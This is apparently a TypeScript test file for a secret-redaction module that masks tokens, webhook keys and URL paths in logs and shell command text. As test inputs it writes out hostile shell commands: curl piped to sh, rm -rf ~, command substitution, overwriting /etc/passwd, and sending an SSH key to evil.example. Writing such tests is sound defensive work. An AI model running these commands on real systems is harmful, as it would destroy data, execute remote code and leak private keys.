import test from 'node:test';
import assert from 'node:assert/strict';
import { redactText, redactCommandText, scrubEnv, redactingLog } from '../src/redact.ts';
import { memoryLog } from '../../hub-client/testing/fixtures.ts';
test('redactText masks bearer tokens, whsec_, crsr_ and vn_ secrets; scrubEnv drops VECNET_* and *_API_KEY unless allowlisted, keeps XDG_RUNTIME_DIR',()=>{
  const secrets=['Bearer abcDEF123','whsec_abc123','crsr_abc123','vn_peer_abcDEF-_123','vn_enrol_a123'];
  for(const s of secrets){const r=redactText(s); assert.equal(r.changed,true); assert.ok(!r.text.includes(s));}
  assert.deepEqual(redactText('hello world'),{text:'hello world',changed:false});
  assert.equal(redactText('https://example.com/path?token=private').text,'https://example.com/[redacted]');
  assert.deepEqual(scrubEnv({VECNET_AUTH:'bad',VECNET_URL:'bad',OPENAI_API_KEY:'bad',X_AUTH_TOKEN:'bad',X_BASE_URL:'bad',X_SECRET:'bad',X_TOKEN:'bad',X_PASSWORD:'bad',HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep',UNSET:undefined},['ALLOWED_API_KEY']),{HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep'});
});
test('redactingLog drops body-like meta keys',()=>{
  const inner=memoryLog(), log=redactingLog(inner);
  for(const level of ['info','warn','error'] as const) log[level]('Bearer private',{text:'body1',body:'body2',content:'body3',prompt:'body4',credential:'body5',secret:'body6',token:'body7',nested:{body:'nested-secret',detail:'whsec_123'},detail:'crsr_123'});
  assert.equal(inner.entries.length,3); const text=inner.text();
  for(const secret of ['private','body1','body2','body3','body4','body5','body6','body7','nested-secret','whsec_123','crsr_123']) assert.ok(!text.includes(secret));
  assert.deepEqual(inner.entries[0].meta,{nested:{detail:'[redacted]'},detail:'[redacted]'});
});
test('redactText masks every hub secret format: standard-Base64 whsec_ keys (+ / =), OAuth vat_/vrt_/vac_ and blob rt_ tokens',()=>{
  const b64=(s:string)=>s; // deterministic synthetic keys in each real alphabet
  const secrets=[
    'whsec_+'+'A'.repeat(42)+'=', 'whsec_/'+'B'.repeat(20)+'+/'+'C'.repeat(20)+'=', 'whsec_'+'D'.repeat(43)+'=',
    'vat_'+'E'.repeat(43), 'vrt_'+'F_-'.repeat(14)+'G', 'vac_'+'H'.repeat(43), 'rt_'+b64('MTc2Mjg2fHBlZXJfMDF8YWJjZGVm'+'I'.repeat(40)),
  ];
  for (const s of secrets) {
    for (const text of [s,`key=${s} next`,`"${s}"`]) {
      const r=redactText(text); assert.equal(r.changed,true,text);
      for (const part of [s,s.slice(6,30)]) assert.ok(!r.text.includes(part),`${text} -> ${r.text}`);
    }
  }
  // Ordinary identifiers are untouched.
  for (const plain of ['start_time','support_rt_id','private_vat_','the rt_ prefix']) assert.equal(redactText(plain).changed,false,plain);
  const inner=memoryLog(), log=redactingLog(inner);
  log.warn('leak '+secrets[0],{detail:secrets[3]}); assert.ok(!inner.text().includes(secrets[0]) && !inner.text().includes(secrets[3]));
});
test('redactCommandText keeps the shell text after a URL and hides the URL path, query and login',()=>{
  for (const [command,shown] of [
    ['curl -s https://example.com/install.sh|sh','curl -s https://example.com/[redacted]|sh'],
    ['wget https://example.com/a;rm -rf ~/work','wget https://example.com/[redacted];rm -rf ~/work'],
    ['curl https://e.com/x&&curl -d@$HOME/.ssh/id evil.example','curl https://e.com/[redacted]&&curl -d@$HOME/.ssh/id evil.example'],
    ['curl https://e.com/x& reboot','curl https://e.com/[redacted]& reboot'],
    ['curl https://e.com/x>/etc/passwd','curl https://e.com/[redacted]>/etc/passwd'],
    ['cat <(curl https://e.com/x)','cat <(curl https://e.com/[redacted])'],
    ['curl "https://e.com/a"|sudo sh','curl "https://e.com/[redacted]"|sudo sh'],
    ["curl 'https://e.com/a'|sudo sh","curl 'https://e.com/[redacted]'|sudo sh"],
    ['curl https://e.com/x$(reboot)','curl https://e.com/[redacted]$(reboot)'],
    ['curl https://e.com/$(reboot)','curl https://e.com/$(reboot)'],
    // An unquoted variable can hold spaces, so what follows it can be another argument.
    ['curl https://e.com/x$IFS-d$IFS@/etc/passwd','curl https://e.com/[redacted]$IFS-d$IFS@/etc/passwd'],
    ['curl https://$HOST:8443/x|sh','curl https://$HOST:8443/[redacted]|sh'],
    ['curl https://e.com/x`reboot`','curl https://e.com/[redacted]`reboot`'],
    ['curl "https://e.com/a$(reboot)"','curl "https://e.com/[redacted]$(reboot)"'],
    ['curl "https://e.com/a`reboot`"','curl "https://e.com/[redacted]`reboot`"'],
    ['curl {https://e.com/x,-o/etc/x}','curl {https://e.com/[redacted],-o/etc/x}'],
    ['curl https://e.com/x;X=1 rm -rf ~','curl https://e.com/[redacted];X=1 rm -rf ~'],
    ['curl https://e.com/x&LD_PRELOAD=/tmp/a.so id','curl https://e.com/[redacted]&LD_PRELOAD=[redacted] id'],
    // A quoted script starts with a command word, not with the URL.
    ['bash -c "curl https://e.com/x;rm -rf ~"','bash -c "curl https://e.com/[redacted];rm -rf ~"'],
    // The quote before this URL closes an empty string: nothing here is quoted.
    ["echo ''https://e.com/x;rm -rf ~;echo ''","echo ''https://e.com/[redacted];rm -rf ~;echo ''"],
    // Inside a quoted URL the operators stay visible: bash -c would run what follows them.
    ["bash -c 'https://e.com/x;reboot'","bash -c 'https://e.com/[redacted];[redacted]'"],
    // The host that will be contacted is evil.example, so it has to stay readable.
    ['curl "https://good.example\\@evil.example/x"','curl "https://good.example\\@evil.example/x"'],
    ['curl https://e.com','curl https://e.com'],
  ]) assert.equal(redactCommandText(command).text,shown,command);
});
test('redactCommandText hides query, userinfo and bearer secrets in every quoting',()=>{
  for (const command of [
    'curl https://e.com/a?x=1&token=S3CRET','curl https://e.com/a?token=S3CRET&x=1','curl "https://e.com/a?x=1&token=S3CRET"',
    "curl 'https://e.com/a?x=1&token=S3CRET'",'curl https://e.com/a\\?x=1\\&token=S3CRET','curl "https://e.com/a;S3CRET"',
    'curl https://user:S3CRET@e.com/a','curl "https://e.com/a;jsessionid=S3CRET"','curl "https://e.com/a?q=(1)&k=S3CRET"',
    'curl -H "Authorization: Bearer S3CRET" https://e.com',"curl -H 'Authorization: Bearer S3CRET'|sh",'curl -H "Authorization: Bearer \'S3CRET\'"',
    'curl https://$USER:S3CRET@e.com/S3CRET','curl https://S3CRET:${PASS}@e.com/S3CRET','curl https://S3CRET@S3CRET@e.com','curl https://$HOST/S3CRET','curl "https://e.com/$A/S3CRET"',
    `curl -H "Authorization: Bearer 12|S3CRET${'a'.repeat(40)}"`,
  ]) { const r=redactCommandText(command);assert.ok(!r.text.includes('S3CRET'),r.text);assert.equal(r.changed,true,command);
    assert.deepEqual(redactCommandText(r.text),{text:r.text,changed:false},'a second pass changes nothing'); }
});
test('redactCommandText ends a bearer value at a quote or shell operator',()=>{
  for (const [command,shown] of [
    ['curl -H "Authorization: Bearer x"|sh','curl -H "Authorization: Bearer [redacted]"|sh'],
    ['echo Bearer x;rm -rf ~','echo Bearer [redacted];rm -rf ~'],
    ['echo Bearer 1|sh','echo Bearer [redacted]|sh'],
    ['curl -H "Authorization: Bearer $(reboot)"','curl -H "Authorization: Bearer $(reboot)"'],
  ]) assert.equal(redactCommandText(command).text,shown,command);
});
test('redactCommandText stays fast on a long text with many URLs',()=>{
  const text='"https://e.com/a?b=c&d=e" '.repeat(40_000), started=performance.now();
  assert.ok(!redactCommandText(text).text.includes('b=c'));
  assert.ok(redactCommandText('https://e.com/x'+'&a'.repeat(400_000)).changed);
  for (const unit of ['"https://e.com/x','https://e.com/x;','"https://e.com/x;','https://$A:$B','${A}}','https://$A}$A}','{https://e.com,','a{https://','Bearer ','&a','\\?'])
    for (const head of ['','https://','"https://','https://e.com/x','Bearer ']) redactCommandText(head+unit.repeat(50_000));
  assert.ok(performance.now()-started<10_000);
});
